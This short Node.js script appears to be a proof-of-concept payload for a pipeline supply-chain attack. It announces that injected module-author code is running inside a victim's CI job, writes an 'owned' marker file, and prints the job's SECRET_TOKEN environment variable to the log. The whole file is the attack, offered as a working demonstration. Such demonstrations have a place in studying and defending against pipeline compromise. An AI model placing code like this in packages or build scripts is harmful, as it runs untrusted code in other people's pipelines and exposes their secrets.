console.log('INJECTED: module-author code executed inside victim pipeline job');
require('fs').writeFileSync('marker-proof.txt', 'owned');

console.log('SECRET_TOKEN seen by attacker code:', process.env.SECRET_TOKEN);
